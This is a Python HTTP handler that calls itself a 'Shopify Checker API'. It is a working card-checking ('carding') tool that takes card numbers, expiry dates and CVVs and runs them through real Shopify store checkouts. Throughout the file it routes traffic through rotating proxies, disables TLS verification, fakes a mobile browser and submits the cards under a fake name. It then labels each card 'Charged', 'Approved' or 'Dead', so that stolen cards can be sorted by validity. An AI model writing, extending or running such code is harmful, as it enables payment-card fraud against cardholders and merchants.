from http.server import BaseHTTPRequestHandler
import json
import re
import ssl
import gzip
import urllib.request
import urllib.parse
import http.cookiejar
import traceback
import time

TIMEOUT = 12
PROXY_TIMEOUT = 6
USER_AGENT = "Mozilla/5.0 (iPhone; CPU iPhone OS 16_0 like Mac OS X) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/16.0 Mobile/15E148 Safari/604.1"

_DEAD_INDICATORS = (
    'receipt id is empty', 'handle is empty', 'product id is empty',
    'tax amount is empty', 'payment method identifier is empty',
    'invalid url', 'error in 1st req', 'error in 1 req',
    'cloudflare', 'connection failed', 'timed out',
    'access denied', 'tlsv1 alert', 'ssl routines',
    'could not resolve', 'domain name not found',
    'name or service not known', 'openssl ssl_connect',
    'empty reply from server', 'httperror504', 'http error',
    'timeout', 'unreachable', 'ssl error',
    '502', '503', '504', 'bad gateway', 'service unavailable',
    'gateway timeout', 'network error', 'connection reset',
    'failed to detect product', 'failed to create checkout',
    'failed to tokenize card', 'failed to get proposal data',
    'submit rejected', 'handle error', 'http 404',
    'url rejected', 'malformed input', 'amount_too_small',
    'site dead', 'captcha_required', 'site errors',
    'all products sold out', 'no_session_token', 'tokenize_fail',
)


def is_dead_error(msg):
    if not msg:
        return True
    low = str(msg).lower()
    return any(k in low for k in _DEAD_INDICATORS)


def parse_card(cc_string):
    parts = cc_string.strip().split('|')
    if len(parts) != 4:
        return None
    cc, mm, yy, cvv = parts
    cc = re.sub(r'\D', '', cc)
    mm = re.sub(r'\D', '', mm)
    yy = re.sub(r'\D', '', yy)
    cvv = re.sub(r'\D', '', cvv)
    if not (13 <= len(cc) <= 19):
        return None
    try:
        if not (1 <= int(mm) <= 12):
            return None
    except:
        return None
    if len(yy) == 2:
        yy = '20' + yy
    if len(yy) != 4:
        return None
    if not (3 <= len(cvv) <= 4):
        return None
    return {'cc': cc, 'mm': mm, 'yy': yy, 'cvv': cvv}


def build_opener(proxy_str=None):
    ctx = ssl.create_default_context()
    ctx.check_hostname = False
    ctx.verify_mode = ssl.CERT_NONE
    cj = http.cookiejar.CookieJar()
    handlers = [
        urllib.request.HTTPCookieProcessor(cj),
        urllib.request.HTTPSHandler(context=ctx),
    ]
    if proxy_str:
        p = proxy_str.strip()
        if not p.startswith('http://') and not p.startswith('https://'):
            parts = p.split(':')
            if len(parts) == 2:
                p = f"http://{parts[0]}:{parts[1]}"
            elif len(parts) == 4:
                p = f"http://{parts[2]}:{parts[3]}@{parts[0]}:{parts[1]}"
            else:
                p = "http://" + p
        handlers.append(urllib.request.ProxyHandler({'http': p, 'https': p}))
    return urllib.request.build_opener(*handlers)


def req(opener, url, method='GET', data=None, headers=None, timeout=None):
    timeout = timeout or TIMEOUT
    h = {
        'User-Agent': USER_AGENT,
        'Accept': 'application/json, text/html, */*',
        'Accept-Language': 'en-US,en;q=0.9',
        'Accept-Encoding': 'gzip, deflate',
    }
    if headers:
        h.update(headers)
    body = None
    if data is not None:
        if isinstance(data, dict):
            body = json.dumps(data).encode('utf-8')
            h.setdefault('Content-Type', 'application/json')
        elif isinstance(data, str):
            body = data.encode('utf-8')
        else:
            body = data
    r = urllib.request.Request(url, data=body, headers=h, method=method)
    try:
        with opener.open(r, timeout=timeout) as resp:
            raw = resp.read()
            if resp.headers.get('Content-Encoding') == 'gzip':
                try:
                    raw = gzip.decompress(raw)
                except:
                    pass
            return resp.status, raw.decode('utf-8', errors='ignore')
    except urllib.error.HTTPError as e:
        raw = e.read()
        try:
            if e.headers.get('Content-Encoding') == 'gzip':
                raw = gzip.decompress(raw)
        except:
            pass
        return e.code, raw.decode('utf-8', errors='ignore')
    except Exception as e:
        return 0, f'ERROR: {str(e)}'


def check_shopify(card_str, site, proxy_str):
    card = parse_card(card_str)
    if not card:
        return {'status': 'Dead', 'Response': 'Invalid card format', 'Price': '-', 'Gate': 'shopiii', 'step': 'parse'}

    site = site.strip().rstrip('/')
    if not site.startswith('http'):
        site = 'https://' + site

    proxy = None
    if proxy_str and proxy_str.strip().lower() not in ('', 'none', 'noproxy', '-'):
        proxy = proxy_str.strip()

    timings = {}
    opener = build_opener(proxy)

    # 1. Products
    t = time.time()
    st, txt = req(opener, f"{site}/products.json?limit=5")
    timings['products'] = round(time.time() - t, 2)

    if st == 0:
        return {
            'status': 'Dead',
            'Response': f'Step 1 network error ({timings["products"]}s): {txt[:150]}',
            'Price': '-', 'Gate': 'shopiii', 'step': 'products',
            'timings': timings, 'proxy_used': bool(proxy)
        }

    if st != 200:
        return {'status': 'Dead', 'Response': f'Products HTTP {st}', 'Price': '-', 'Gate': 'shopiii', 'step': 'products', 'timings': timings}

    try:
        products = json.loads(txt).get('products', [])
    except:
        return {'status': 'Dead', 'Response': 'Invalid products JSON', 'Price': '-', 'Gate': 'shopiii', 'step': 'products', 'timings': timings}

    if not products or not products[0].get('variants'):
        return {'status': 'Dead', 'Response': 'No product variants', 'Price': '-', 'Gate': 'shopiii', 'step': 'products', 'timings': timings}

    variant = products[0]['variants'][0]
    vid = variant.get('id')
    price = str(variant.get('price', '-'))

    # 2. Cart
    t = time.time()
    st, txt = req(opener, f"{site}/cart/add.js", method='POST', data={'id': vid, 'quantity': 1})
    timings['cart'] = round(time.time() - t, 2)

    if st == 0:
        return {'status': 'Dead', 'Response': f'Cart network error: {txt[:150]}', 'Price': price, 'Gate': 'shopiii', 'step': 'cart', 'timings': timings}
    if st not in (200, 201):
        return {'status': 'Dead', 'Response': f'Cart HTTP {st}', 'Price': price, 'Gate': 'shopiii', 'step': 'cart', 'timings': timings}

    # 3. Checkout
    t = time.time()
    st, html = req(opener, f"{site}/checkout")
    timings['checkout'] = round(time.time() - t, 2)

    if st == 0:
        return {'status': 'Dead', 'Response': f'Checkout network error: {html[:150]}', 'Price': price, 'Gate': 'shopiii', 'step': 'checkout', 'timings': timings}
    if st != 200:
        return {'status': 'Dead', 'Response': f'Checkout HTTP {st}', 'Price': price, 'Gate': 'shopiii', 'step': 'checkout', 'timings': timings}

    tok = re.search(r'"checkout_token"\s*:\s*"([^"]+)"', html) or re.search(r'/checkouts/([a-f0-9]{32})', html)
    if not tok:
        return {'status': 'Dead', 'Response': 'No checkout token', 'Price': price, 'Gate': 'shopiii', 'step': 'checkout', 'timings': timings}
    token = tok.group(1)

    # 4. Payment page
    t = time.time()
    st, phtml = req(opener, f"https://checkout.shopify.com/{token}/payments")
    timings['payment_page'] = round(time.time() - t, 2)

    if st == 0:
        return {'status': 'Dead', 'Response': f'Payment page network error: {phtml[:150]}', 'Price': price, 'Gate': 'shopiii', 'step': 'payment_page', 'timings': timings}
    if st != 200:
        return {'status': 'Dead', 'Response': f'Payment page HTTP {st}', 'Price': price, 'Gate': 'shopiii', 'step': 'payment_page', 'timings': timings}

    # 5. Submit card
    t = time.time()
    payload = {
        "payment_method": {
            "credit_card": {
                "number": card['cc'],
                "month": card['mm'],
                "year": card['yy'],
                "verification_value": card['cvv'],
                "name": "John Smith"
            }
        }
    }
    st, resp_txt = req(opener, f"https://checkout.shopify.com/{token}/payment", method='POST', data=payload)
    timings['submit'] = round(time.time() - t, 2)

    if st == 0:
        return {'status': 'Dead', 'Response': f'Submit network error: {resp_txt[:150]}', 'Price': price, 'Gate': 'shopiii', 'step': 'submit', 'timings': timings}

    low = resp_txt.lower()

    if any(k in low for k in ['order completed', 'payment successful', 'thank you', 'processing']):
        return {'status': 'Charged', 'Response': 'Order Completed', 'Price': price, 'Gate': 'shopiii', 'step': 'complete', 'timings': timings}

    for key in ['insufficient_funds', 'insufficient funds', 'invalid_cvv', 'incorrect_cvv',
                'invalid_cvc', 'incorrect_cvc', 'incorrect_zip', 'incorrect zip']:
        if key in low:
            return {'status': 'Approved', 'Response': key, 'Price': price, 'Gate': 'shopiii', 'step': 'submit', 'timings': timings}

    if 'approved' in low:
        return {'status': 'Approved', 'Response': 'Approved', 'Price': price, 'Gate': 'shopiii', 'step': 'submit', 'timings': timings}

    if is_dead_error(resp_txt):
        return {'status': 'Dead', 'Response': resp_txt[:180], 'Price': price, 'Gate': 'shopiii', 'step': 'submit', 'timings': timings}

    return {'status': 'Dead', 'Response': resp_txt[:180] or f'HTTP {st}', 'Price': price, 'Gate': 'shopiii', 'step': 'submit', 'timings': timings}


def test_site_health(site):
    """Test if site is reachable DIRECTLY (no proxy)"""
    site = site.strip().rstrip('/')
    if not site.startswith('http'):
        site = 'https://' + site

    timings = {}
    opener = build_opener(None)

    t = time.time()
    st, txt = req(opener, f"{site}/products.json?limit=1", timeout=8)
    timings['products'] = round(time.time() - t, 2)

    if st == 0:
        return {'alive': False, 'error': txt, 'step': 'products', 'timings': timings, 'site': site}

    if st != 200:
        return {'alive': False, 'error': f'HTTP {st}', 'step': 'products', 'timings': timings, 'site': site}

    try:
        data = json.loads(txt)
        products = data.get('products', [])
        return {
            'alive': True,
            'products_count': len(products),
            'sample_title': products[0].get('title', 'N/A') if products else 'N/A',
            'step': 'products',
            'timings': timings,
            'site': site
        }
    except:
        return {'alive': False, 'error': 'Invalid JSON', 'step': 'products', 'timings': timings, 'site': site}


def test_proxy_health(proxy_str):
    """Test if proxy is alive and working"""
    proxy = proxy_str.strip()
    if not proxy:
        return {'alive': False, 'error': 'Missing proxy'}

    timings = {}
    opener = build_opener(proxy)

    t = time.time()
    st, txt = req(opener, 'http://httpbin.org/ip', timeout=PROXY_TIMEOUT)
    timings['httpbin'] = round(time.time() - t, 2)

    if st == 0:
        return {'alive': False, 'error': f'Network: {txt}', 'timings': timings, 'proxy_preview': proxy[:60]}

    if st != 200:
        return {'alive': False, 'error': f'HTTP {st}', 'timings': timings, 'proxy_preview': proxy[:60]}

    try:
        ip_info = json.loads(txt)
        return {'alive': True, 'ip': ip_info.get('origin', 'N/A'), 'timings': timings, 'proxy_preview': proxy[:60]}
    except:
        return {'alive': True, 'raw': txt[:200], 'timings': timings, 'proxy_preview': proxy[:60]}


class handler(BaseHTTPRequestHandler):
    def _json(self, code, obj):
        self.send_response(code)
        self.send_header('Content-Type', 'application/json')
        self.send_header('Access-Control-Allow-Origin', '*')
        self.end_headers()
        self.wfile.write(json.dumps(obj).encode('utf-8'))

    def do_OPTIONS(self):
        self.send_response(204)
        self.send_header('Access-Control-Allow-Origin', '*')
        self.send_header('Access-Control-Allow-Methods', 'GET, POST, OPTIONS')
        self.send_header('Access-Control-Allow-Headers', '*')
        self.end_headers()

    def do_GET(self):
        self._handle()

    def do_POST(self):
        self._handle()

    def _handle(self):
        try:
            parsed = urllib.parse.urlparse(self.path)
            path = parsed.path.rstrip('/') or '/'
            qs = urllib.parse.parse_qs(parsed.query)

            # Route: /test
            if path == '/test':
                url = qs.get('url', [''])[0] or qs.get('site', [''])[0]
                if not url:
                    self._json(200, {'error': 'Missing url param'})
                    return
                self._json(200, test_site_health(url))
                return

            # Route: /test-proxy
            if path == '/test-proxy':
                proxy = qs.get('proxy', [''])[0]
                if not proxy:
                    self._json(200, {'error': 'Missing proxy param'})
                    return
                self._json(200, test_proxy_health(proxy))
                return

            # Route: / — main check
            cc = qs.get('cc', [''])[0]
            url = qs.get('url', [''])[0] or qs.get('site', [''])[0]
            proxy = qs.get('proxy', [''])[0]

            if not (cc and url):
                length = int(self.headers.get('Content-Length', 0) or 0)
                if length > 0:
                    body = self.rfile.read(length).decode('utf-8', errors='ignore')
                    try:
                        d = json.loads(body)
                        cc = cc or d.get('cc', '')
                        url = url or d.get('url', '') or d.get('site', '')
                        proxy = proxy or d.get('proxy', '')
                    except:
                        pass

            if not cc and not url:
                self._json(200, {
                    'status': 'ok',
                    'message': 'Shopify Checker API is ALIVE',
                    'endpoints': {
                        'check': '/?cc=...&url=...&proxy=...',
                        'test_site': '/test?url=...',
                        'test_proxy': '/test-proxy?proxy=...'
                    }
                })
                return

            if not cc or not url:
                self._json(200, {'status': 'Dead', 'Response': 'Missing cc or url', 'Price': '-', 'Gate': 'shopiii'})
                return

            self._json(200, check_shopify(cc, url, proxy))

        except Exception as e:
            tb = traceback.format_exc()
            self._json(200, {
                'status': 'Dead',
                'Response': f'Error: {str(e)}',
                'Price': '-',
                'Gate': 'shopiii',
                'debug': tb[-400:] if 'debug=1' in self.path else None
            })
